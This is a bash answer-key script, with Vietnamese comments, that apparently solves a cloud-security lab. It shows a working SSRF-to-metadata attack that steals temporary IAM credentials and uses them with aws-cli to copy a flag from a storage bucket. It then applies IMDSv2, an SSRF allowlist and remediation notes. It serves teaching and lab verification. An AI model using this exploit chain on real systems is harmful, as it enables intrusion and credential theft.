#!/bin/bash
#
# solver.sh - LOI GIAI MAU (chay tren VM client) de tu kiem tra lab da dung dung.
# KHONG phat cho sinh vien. Dung curl/aws-cli (tuong duong thao tac GUI: Chang 1-2 bang
# Firefox, Chang 3 bang aws-cli, Chang 4 bam nut tren trang /admin cua FinPortal).
#
# Luu y threat model: client CHI goi duoc `web` va `storage:9000`. KHONG goi thang imds
# (imds noi bo, chi web goi duoc) -> moi thao tac voi imds deu di qua web.
set -uo pipefail

WEB="${WEB:-web}"
STORAGE="${STORAGE:-storage}"
# Dia chi noi bo cua imds (web se goi ho qua SSRF). Dung ten 'imds' resolve tren web.
IMDS_INTERNAL="${IMDS_INTERNAL:-imds}"

enc() { python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$1"; }

echo "== [1/4] Chang 1 - discover_ssrf: ep FinPortal tai ho dich noi bo =="
curl -s "http://$WEB:8080/import?document_url=$(enc http://127.0.0.1:8080/health)"; echo
curl -s "http://$WEB:8080/import?document_url=$(enc http://$IMDS_INTERNAL/latest/meta-data/)"; echo

echo "== [2/4] Chang 2 - steal_credentials: SSRF -> IMDS -> credential tam thoi =="
ROLE=$(curl -s "http://$WEB:8080/import?document_url=$(enc http://$IMDS_INTERNAL/latest/meta-data/iam/security-credentials/)" | tr -d '\r\n')
echo "Role: $ROLE"
CREDS=$(curl -s "http://$WEB:8080/import?document_url=$(enc http://$IMDS_INTERNAL/latest/meta-data/iam/security-credentials/$ROLE)")
echo "$CREDS" | tee ~/creds.txt
AK=$(echo "$CREDS" | jq -r .AccessKeyId)
SK=$(echo "$CREDS" | jq -r .SecretAccessKey)
echo "AccessKeyId=$AK"

echo "== [3/4] Chang 3 - access_storage_get_flag: aws-cli + credential danh cap =="
export AWS_ACCESS_KEY_ID="$AK"
export AWS_SECRET_ACCESS_KEY="$SK"
unset AWS_SESSION_TOKEN
export AWS_DEFAULT_REGION=us-east-1
aws --endpoint-url "http://$STORAGE:9000" s3 ls
aws --endpoint-url "http://$STORAGE:9000" s3 ls "s3://fin-reports/"
aws --endpoint-url "http://$STORAGE:9000" s3 cp "s3://fin-reports/flag.txt" ./flag.txt
cat ./flag.txt; echo
cp ./flag.txt ~/loot.txt
echo "Flag luu vao ~/loot.txt: $(cat ~/loot.txt)"

echo "== [4/4] Chang 4 - harden_ssrf_imds (qua trang /admin cua FinPortal) =="
echo "-- 4a. Bat IMDSv2 (web chuyen tiep sang imds) --"
curl -s -X POST "http://$WEB:8080/admin/enable-imdsv2"; echo
echo "-- 4b. SSRF co dien gio bi IMDSv2 tu choi (ky vong 401) --"
curl -s -o /dev/null -w "HTTP_STATUS=%{http_code}\n" \
  "http://$WEB:8080/import?document_url=$(enc http://$IMDS_INTERNAL/latest/meta-data/iam/security-credentials/$ROLE)"
echo "-- 4c. Minh hoa IMDSv2 hop le (web chuyen tiep) --"
curl -s "http://$WEB:8080/admin/imdsv2-demo" | jq .
echo "-- 4d. Bat allowlist chong SSRF tren FinPortal --"
curl -s -X POST "http://$WEB:8080/admin/harden"; echo
echo "-- 4e. SSRF toi imds gio bi chan o tang ung dung (ky vong 403) --"
curl -s -o /dev/null -w "HTTP_STATUS=%{http_code}\n" \
  "http://$WEB:8080/import?document_url=$(enc http://$IMDS_INTERNAL/latest/meta-data/iam/security-credentials/$ROLE)"
echo "-- 4f. Ghi remediation.txt --"
cat > ~/remediation.txt <<'EOF'
1. Chong SSRF: bat allowlist host + chan dai IP noi bo/link-local (169.254.169.254).
2. IMDSv2: bat buoc token PUT, hop limit = 1.
3. Least privilege: role chi s3:GetObject tren prefix cu the, khong list/ghi toan bucket.
EOF
cat ~/remediation.txt

echo; echo "== HOAN TAT solver.sh =="
